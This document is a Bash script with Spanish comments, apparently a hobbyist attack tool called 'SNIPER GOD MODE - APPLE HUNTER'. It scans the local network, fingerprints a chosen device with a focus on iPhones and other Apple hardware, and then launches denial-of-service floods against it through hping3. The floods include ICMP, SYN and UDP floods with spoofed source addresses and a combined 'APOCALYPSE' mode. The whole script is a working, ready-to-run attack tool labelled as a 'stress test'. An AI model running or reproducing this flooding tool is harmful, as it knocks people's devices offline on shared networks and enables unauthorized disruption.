#!/bin/bash

# ==========================================
# SNIPER GOD MODE - APPLE HUNTER
# Autor: BLEXS
# Mejoras: Detección profunda de iPhone/iOS ocultos
# ==========================================

RED='\033[0;31m'
GREEN='\033[0;32m'
BLUE='\033[0;34m'
YELLOW='\033[1;33m'
CYAN='\033[0;36m'
NC='\033[0m'

# 1. ROOT CHECK
if [ "$EUID" -ne 0 ]; then echo -e "${RED}[!] Error: Sudo requerido.${NC}"; exit 1; fi

# 2. CHECKLIST
echo -e "${BLUE}=========================================${NC}"
echo -e "${BLUE}⚙️  VERIFICANDO ARSENAL${NC}"
DEPENDENCIES=(arp-scan nmap hping3 bc)
UPDATE_DONE=false

for tool in "${DEPENDENCIES[@]}"; do
    echo -ne "   [*] Buscando $tool... "
    if ! command -v "$tool" &> /dev/null; then
        echo -e "${YELLOW}INSTALANDO${NC}"
        if [ "$UPDATE_DONE" = false ]; then apt-get update -qq; UPDATE_DONE=true; fi
        apt-get install -y "$tool" > /dev/null 2>&1
    else
        echo -e "${GREEN}[✔] OK${NC}"
    fi
done
echo -e "${GREEN}Sistemas listos.${NC}"
sleep 1

# Trap
trap_ctrl_c() {
    echo -e "\n${RED}[!] Deteniendo...${NC}"
    kill $(jobs -p) 2>/dev/null
    rm -f "/tmp/targets.txt" "/tmp/deep_scan.txt" 2>/dev/null
    tput cnorm
    exit 0
}
trap trap_ctrl_c SIGINT

# --- BUCLE PRINCIPAL ---
while true; do
    clear
    echo -e "${BLUE}=========================================${NC}"
    echo -e "${BLUE}🎛️  SELECTOR DE INTERFAZ${NC}"
    
    AVAILABLE_IFACES=$(ip -o link show | awk -F': ' '{print $2}' | grep -v "lo")
    i=1
    declare -A IFACE_MAP
    
    for iface in $AVAILABLE_IFACES; do
        IP_ADDR=$(ip -o -f inet addr show dev "$iface" 2>/dev/null | awk '{print $4}' | cut -d/ -f1 | head -n1)
        [ -z "$IP_ADDR" ] && IP_ADDR="Sin IP (Inactiva)"
        COLOR=$GREEN
        if [[ "$IP_ADDR" == *"Sin IP"* ]]; then COLOR=$RED; fi
        echo -e "    [$i] ${COLOR}$iface${NC} \t($IP_ADDR)"
        IFACE_MAP[$i]=$iface
        ((i++))
    done
    echo ""
    echo -e "    [Q] ${RED}Salir${NC}"
    
    DEFAULT_IFACE=$(ip route | grep default | awk '{print $5}' | head -n 1)
    read -p "Selecciona NÚMERO (Enter para $DEFAULT_IFACE): " SELECTION
    
    if [[ "$SELECTION" == "q" ]] || [[ "$SELECTION" == "Q" ]]; then exit 0; fi
    if [ -z "$SELECTION" ]; then IFACE=$DEFAULT_IFACE
    elif [[ "$SELECTION" =~ ^[0-9]+$ ]] && [ -n "${IFACE_MAP[$SELECTION]}" ]; then IFACE=${IFACE_MAP[$SELECTION]}
    else IFACE=$SELECTION; fi

    MY_IP=$(ip -o -f inet addr show dev "$IFACE" 2>/dev/null | awk '{print $4}' | cut -d/ -f1 | head -n1)
    if [ -z "$MY_IP" ]; then echo -e "\n${RED}[!] Interfaz sin IP.${NC}"; read -p "Enter..."; continue; fi

    # --- BUCLE SCANNER ---
    while true; do
        clear
        echo -e "${BLUE}🔭 ESCANEANDO RED ($IFACE)...${NC}"
        HOSTS_FILE="/tmp/targets.txt"
        arp-scan --localnet --interface="$IFACE" --ignoredups --retry=3 > "$HOSTS_FILE" 2>/dev/null
        COUNT=$(grep -c -E "([0-9]{1,3}\.){3}[0-9]{1,3}" "$HOSTS_FILE")
        
        if [ "$COUNT" -eq 0 ]; then
            echo -e "${YELLOW}[!] Fallback Nmap...${NC}"
            SUBNET=$(ip -o -f inet addr show dev "$IFACE" | awk '{print $4}' | head -n1)
            nmap -sn -n "$SUBNET" | grep "Nmap scan report" | awk '{print $5 " 00:00:00:00:00:00 (Desconocido-Nmap)"}' > "$HOSTS_FILE"
            COUNT=$(grep -c -E "([0-9]{1,3}\.){3}[0-9]{1,3}" "$HOSTS_FILE")
        fi

        declare -a IP_LIST; declare -a VENDOR_LIST; c=1
        echo ""; echo -e "${GREEN} # | IP                  | FABRICANTE${NC}"
        echo "---------------------------------------------------------"
        while read -r line; do
            if [[ "$line" =~ ([0-9]{1,3}\.){3}[0-9]{1,3} ]]; then
                IP=$(echo "$line" | awk '{print $1}')
                VENDOR=$(echo "$line" | cut -f3-)
                IP_LIST[$c]=$IP; VENDOR_LIST[$c]=$VENDOR
                printf "${CYAN}[%d]${NC} | %-19s | %s\n" "$c" "$IP" "${VENDOR:0:30}"
                ((c++))
            fi
        done < <(grep -E "([0-9]{1,3}\.){3}[0-9]{1,3}" "$HOSTS_FILE")
        echo "---------------------------------------------------------"

        echo ""; echo -e "Opciones: [r] ${YELLOW}Refrescar${NC} | [m] ${BLUE}Menú${NC} | [q] ${RED}Salir${NC}"
        read -p "🎯 Objetivo u Opción: " TARGET_INDEX
        
        if [[ "$TARGET_INDEX" == "q" ]]; then exit 0; fi
        if [[ "$TARGET_INDEX" == "m" ]]; then TARGET_INDEX="MENU"; break; fi
        if [[ "$TARGET_INDEX" == "r" ]]; then continue; fi

        if [[ "$TARGET_INDEX" =~ ^[0-9]+$ ]] && [ "$TARGET_INDEX" -lt "$c" ] && [ "$TARGET_INDEX" -gt 0 ]; then
            TARGET_IP=${IP_LIST[$TARGET_INDEX]}
            TARGET_VENDOR=${VENDOR_LIST[$TARGET_INDEX]}
            break
        else echo -e "${RED}Inválido.${NC}"; sleep 1; continue; fi
    done
    if [ "$TARGET_INDEX" == "MENU" ]; then continue; fi

    # --- IDENTIDAD PROFUNDA (EL CORAZÓN DEL CAMBIO) ---
    clear
    echo -e "${YELLOW}[*] Analizando a fondo $TARGET_IP...${NC}"
    echo -e "${YELLOW}[*] Buscando firmas ocultas de Apple...${NC}"
    
    # Escaneo enriquecido: Agrega puertos TCP comunes Y puerto UDP 5353 (mDNS) que es clave para Apple
    # Guardamos TODO el output crudo en un archivo para buscar palabras clave
    nmap -sS -sV -p 21,22,80,443,445,3689,62078,5353,32400 --version-all -O --osscan-limit --max-retries 2 -T4 "$TARGET_IP" > /tmp/deep_scan.txt 2>/dev/null
    
    # Análisis de datos
    RAW_DATA=$(cat /tmp/deep_scan.txt)
    OPEN_PORTS=$(grep "open" /tmp/deep_scan.txt | cut -d/ -f1 | tr '\n' ',' | sed 's/,$//')
    [ -z "$OPEN_PORTS" ] && OPEN_PORTS="Ninguno"
    
    HOSTNAME=$(grep -i "NetBIOS name:" /tmp/deep_scan.txt | cut -d: -f2 | sed 's/ //g')
    [ -z "$HOSTNAME" ] && HOSTNAME="Desconocido"

    # LÓGICA DE DETECCIÓN INTELIGENTE
    CONCLUSION="Dispositivo Desconocido"
    ICONO="❓"

    # 1. Búsqueda de Strings en el output de Nmap (La clave para iPhones ocultos)
    if echo "$RAW_DATA" | grep -q -i "Apple"; then IS_APPLE=true; else IS_APPLE=false; fi
    if echo "$RAW_DATA" | grep -q -i "iPhone"; then IS_IPHONE=true; else IS_IPHONE=false; fi
    if echo "$RAW_DATA" | grep -q -i "iPad"; then IS_IPAD=true; else IS_IPAD=false; fi
    if echo "$RAW_DATA" | grep -q -i "iOS"; then IS_IOS=true; else IS_IOS=false; fi

    # 2. Motor de Deducción
    if [ "$IS_IPHONE" = true ] || [[ "$OPEN_PORTS" == *"62078"* ]]; then
        CONCLUSION="iPhone (Detectado)"; ICONO="📱"
    elif [ "$IS_IPAD" = true ]; then
        CONCLUSION="iPad (Detectado)"; ICONO="📱"
    elif [ "$IS_IOS" = true ]; then
        CONCLUSION="Dispositivo iOS"; ICONO="📱"
    elif [ "$IS_APPLE" = true ] || [[ "$TARGET_VENDOR" == *"Apple"* ]]; then
        CONCLUSION="Dispositivo Apple Generico"; ICONO="🍏"
        # Refinamiento por puertos
        if [[ "$OPEN_PORTS" == *"3689"* ]]; then CONCLUSION="Apple TV / iTunes"; ICONO="📺"; fi
    elif [[ "$OPEN_PORTS" == *"445"* ]] && [[ "$HOSTNAME" != "Desconocido" ]]; then
        CONCLUSION="PC Windows"; ICONO="💻"
    elif [[ "$OPEN_PORTS" == *"80"* ]] || [[ "$OPEN_PORTS" == *"443"* ]]; then
        CONCLUSION="Servidor Web / Router"; ICONO="🌐"
    fi

    # Si todo falla pero tiene MAC Apple
    if [[ "$CONCLUSION" == "Dispositivo Desconocido" ]] && [[ "$TARGET_VENDOR" == *"Apple"* ]]; then
        CONCLUSION="Apple (Firewall Activo)"; ICONO="🍏"
    fi

    echo ""
    echo -e "${GREEN}=========================================${NC}"
    echo -e "🎯 Objetivo:    $TARGET_IP"
    echo -e "📦 Fabricante:  $TARGET_VENDOR"
    echo -e "🏷️  Host:        ${CYAN}$HOSTNAME${NC}"
    echo -e "🧠 Deducción:   $ICONO ${CYAN}$CONCLUSION${NC}"
    echo -e "${GREEN}=========================================${NC}"

    # --- ATAQUE ---
    echo ""
    read -p "💣 ¿Iniciar STRESS TEST? (s/n): " CONFIRM
    if [[ "$CONFIRM" != "s" ]]; then continue; fi

    echo -e "\n${RED}🔥 ARSENAL${NC}"
    echo "  [1] ICMP Flood"
    echo "  [2] SYN Flood (Web)"
    echo "  [3] UDP Flood (DNS)"
    echo "  [4] ULTRA RANDOM"
    echo -e "  [5] ${RED}☠️  APOCALYPSE (Doble Motor) ☠️${NC}"
    read -p "Opción [1-5]: " OPT

    kill $(jobs -p) 2>/dev/null

    case $OPT in
        1) hping3 --icmp --flood --rand-source "$TARGET_IP" > /dev/null 2>&1 & ;;
        2) hping3 -S -p 80 --flood --rand-source "$TARGET_IP" > /dev/null 2>&1 & ;;
        3) hping3 --udp -p 53 --flood --rand-source "$TARGET_IP" > /dev/null 2>&1 & ;;
        4) hping3 -S --flood --rand-source -d 120 --rand-dest -I "$IFACE" "$TARGET_IP" > /dev/null 2>&1 & ;;
        5) 
           echo -e "${RED}[!] INICIANDO APOCALIPSIS...${NC}"
           hping3 -S --flood --rand-source -p 80 "$TARGET_IP" > /dev/null 2>&1 &
           hping3 --udp --flood -d 1400 -p 53 "$TARGET_IP" > /dev/null 2>&1 &
           ;;
        *) echo "Error"; sleep 1; continue ;;
    esac

    HPING_PID=$!
    tput civis; clear

    echo -e "${RED}🚀 ATAQUE EN CURSO -> $TARGET_IP${NC}"
    echo -e "${YELLOW}Presiona Ctrl+C para DETENER.${NC}"
    echo "--------------------------------------------------"

    if [ -f "/sys/class/net/$IFACE/statistics/tx_bytes" ]; then
        RX_PREV=$(cat /sys/class/net/$IFACE/statistics/tx_bytes)
        PKT_PREV=$(cat /sys/class/net/$IFACE/statistics/tx_packets)
    else echo "Error stats." && kill $(jobs -p) && exit 1; fi
    START_TIME=$(date +%s)

    while true; do
        RX_NOW=$(cat /sys/class/net/$IFACE/statistics/tx_bytes)
        PKT_NOW=$(cat /sys/class/net/$IFACE/statistics/tx_packets)
        BPS=$((RX_NOW - RX_PREV))
        PPS=$((PKT_NOW - PKT_PREV))
        if command -v bc &> /dev/null; then MBPS=$(echo "scale=2; $BPS / 1024 / 1024" | bc); else MBPS=$((BPS / 1024 / 1024)); fi
        ELAPSED=$(( $(date +%s) - START_TIME ))
        RX_PREV=$RX_NOW; PKT_PREV=$PKT_NOW

        echo -e "\033[4A" 
        echo -e "⏱️  Tiempo:      ${CYAN}${ELAPSED}s${NC}        "
        echo -e "💣 Paquetes/seg: ${RED}${PPS} pps${NC}           "
        echo -e "📉 Tráfico/seg:  ${YELLOW}${MBPS} MB/s${NC}        "
        if [ "$OPT" -eq 5 ]; then echo -e "🖥️  Estado:       ${RED}APOCALYPSE ACTIVO${NC}     "; else echo -e "🖥️  Estado:       ${GREEN}EN EJECUCIÓN${NC}            "; fi
        sleep 1
    done
done
